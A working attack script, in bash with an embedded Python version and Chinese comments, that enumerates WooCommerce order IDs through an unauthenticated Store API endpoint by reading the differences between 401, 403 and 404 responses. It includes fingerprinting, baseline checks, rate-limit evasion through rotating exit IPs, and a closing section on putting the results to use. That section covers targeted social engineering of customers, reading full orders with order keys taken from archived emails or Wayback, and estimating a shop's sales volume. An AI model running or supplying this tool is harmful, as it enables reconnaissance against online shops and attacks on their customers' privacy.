#!/usr/bin/env bash
# WC Store API 单订单接口 —— 订单号存在性 oracle（免登录，1 bit）
# 端点: GET /wp-json/wc/store/v1/order/{id}
# 适用: WordPress + WC（Store API 未禁用），/wp-json 匿名可达；Cloudflare 前置不影响
# 代价: 0 账号 / 0 Cookie / 0 Authorization；不返回任何订单字段或 PII（读内容仍需 order_key）
#
# 用法: bash woo_order_oracle.sh https://TARGET 7344000 7344400
#      （区间务必围绕已知订单号上下浮动，不要全量扫整段）

set -u
TARGET="${1:-https://TARGET}"; TARGET="${TARGET%/}"
START="${2:-1}"; END="${3:-100}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BODY=$(mktemp); trap 'rm -f "$BODY"' EXIT

probe() {  # $1=订单号 -> 输出 "code<TAB>body前缀"
  local code
  code=$(curl -s -o "$BODY" -w '%{http_code}' -A "$UA" -H 'Accept: application/json' \
              --max-time 20 "$TARGET/wp-json/wc/store/v1/order/$1")
  printf '%s\t%s\n' "$code" "$(tr -d '\n' < "$BODY" | cut -c1-160)"
}

## 0) 指纹：Store API 是否可用
echo "== fingerprint =="
curl -s -o /dev/null -w 'products: %{http_code}\n' -A "$UA" \
  "$TARGET/wp-json/wc/store/v1/products?per_page=1"
# 200 → 可用；404 + {"code":"rest_no_route"} → 未装 WC / 被 Disable Store API 插件禁用，路线作废

## 1) 双阴性基线（关键，别跳过）
# 两个绝不该存在的号都必须拿到 404，否则说明"全站一个码"，oracle 不成立
echo "== negative baselines (expect 404 + Invalid order ID.) =="
for id in 0 99999999; do printf '%-10s ' "$id"; probe "$id"; done
# 期望 body: {"code":"<prefix>_rest_invalid_order","message":"Invalid order ID.","data":{"status":404}}

## 2) 阳性分支有两条，站点实现不同，两种都要认
# A) 401 + "Invalid order ID or key provided."
#    → 订单存在，请求未带 order_key（常见于不给 guest 分配 WC session 的站）
# B) 403 + "This order belongs to a different customer."
#    → 订单存在，但当前会话（含匿名 guest 会话）与订单归属不匹配
# 注意：403 在这里是"存在"信号，不是 WAF 拦截；必须看 body 的 code/message 才能区分
echo "== positive control: pass a known-existing id, e.g. your own pending order =="
# probe 7344204

## 3) 判据表（只看 body，不看裸状态码）
#  404 + rest_invalid_order  "Invalid order ID."                          → 订单不存在
#  401 + rest_invalid_order  "Invalid order ID or key provided."          → 存在，缺 order_key
#  403 + rest_invalid_user   "This order belongs to a different customer."→ 存在，归属他人/他不会话
#  200 + 订单 JSON                                                        → 带了正确 key（?key=<order_key>），可直接读单
#  400 + "Invalid parameter(s): id"                                       → id 非整数（路由存在旁证）
#  403/429/1015/1020 且 body 非 JSON（CF 页面/空体）                        → 真被 WAF/CF 拦，降速或换出口
#  所有 id（含 99999999）同为 401 或同为 403                               → 路由层先鉴权，oracle 不成立，放弃

## 4) 区间枚举（串行 + 限速；401/403 都记 EXISTS）
echo "== enum $START..$END =="
exists=0; missing=0
for id in $(seq "$START" "$END"); do
  out=$(probe "$id"); code=${out%%$'\t'*}; body=${out#*$'\t'}
  case "$code" in
    401|403) echo "$id EXISTS  [$code] ${body:0:60}"; exists=$((exists+1));;
    404)     missing=$((missing+1));;
    200)     echo "$id READABLE(with key)";;
    429)     echo "$id RATE-LIMITED, sleep 60"; sleep 60;;
    *)       echo "$id OTHER [$code] ${body:0:80}";;
  esac
  sleep 0.6
done
echo "exists=$exists missing=$missing"

## 5) python 版（带重试/统计，推荐；同判据）
cat > woo_order_oracle.py <<'PY'
import sys, time, random, urllib.request, urllib.error
BASE, START, END = sys.argv[1].rstrip('/'), int(sys.argv[2]), int(sys.argv[3])
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

def probe(oid, retries=3):
    url = f'{BASE}/wp-json/wc/store/v1/order/{oid}'
    for i in range(retries):
        req = urllib.request.Request(url, headers={'User-Agent': UA, 'Accept': 'application/json'})
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                return r.status, r.read(400).decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            body = e.read(400).decode('utf-8', 'replace')
            if e.code in (429, 503) and i + 1 < retries:
                time.sleep(30); continue
            return e.code, body
        except Exception as e:
            if i + 1 < retries: time.sleep(5); continue
            return -1, str(e)

exists, missing = [], 0
for oid in range(START, END + 1):
    code, body = probe(oid)
    if code in (401, 403):          # 401=缺 key，403=归属他人，两者都是“存在”
        exists.append(oid); print(oid, 'EXISTS', code, flush=True)
    elif code == 404: missing += 1
    elif code == 200: print(oid, 'READABLE(with key)', flush=True)
    else: print(oid, code, body[:120], flush=True)
    time.sleep(0.6 + random.random() * 0.4)
print(f'\nexists={len(exists)} missing={missing}\norder ids: {exists}')
PY
# python3 woo_order_oracle.py https://TARGET 7344000 7344400

## 6) 存在性确认之后能干什么（只读，别对 200 的订单做写操作）
# - 订单号本身就是 PII 关联键：配合「凭单号查进度」「邮件通知」类页面（需邮箱/后6位）做定向社工
# - 结算回跳形如 /checkout/order-received/<id>/?key=wc_order_xxxx
#   → 从归档邮件 / Referer / Wayback 抓到一次完整 URL，即可用本 oracle 先确认 id 仍有效，
#     再用 ?key=<order_key> 直读（200）订单详情
# - 订单号连续递增、跨度可推算真实营业量与增长节奏，用于评估站点规模
# - 目标站点变体：同一接口对 guest 订单可能返回 403（rest_invalid_user）而非 401，
#   两种都得当成"存在"，否则会把整段区间误判为不存在

## 7) 失败时的常见原因（排错顺序）
# a) 全部 404：id 超出当前订单号范围（新站从 1 起、或做了订单号前缀/偏移）；先下一单拿阳性对照
# b) 全部 401/403：REST 层注册了权限回调，或前置反代统一一个码；改试 ?rest_route=/wc/store/v1/order/<id>
# c) 429 / 1015 / 1020 / CF 挑战页：速率限制 → 降到 1 req/2s 并轮换出口；被 1020 封就收手
# d) 404 + {"code":"rest_no_route"}：Store API 被插件禁用，此路线作废
# e) 200 但 body 是站点首页 HTML：路径被 rewrite 到前端，用 ?rest_route= 形式复核
# f) wp-json 被挪走：所有请求改用 https://TARGET/?rest_route=/wc/store/v1/order/<id>
# 相关：传统 /wp-json/wc/v3/orders/<id> 需 consumer key，不能用于本 oracle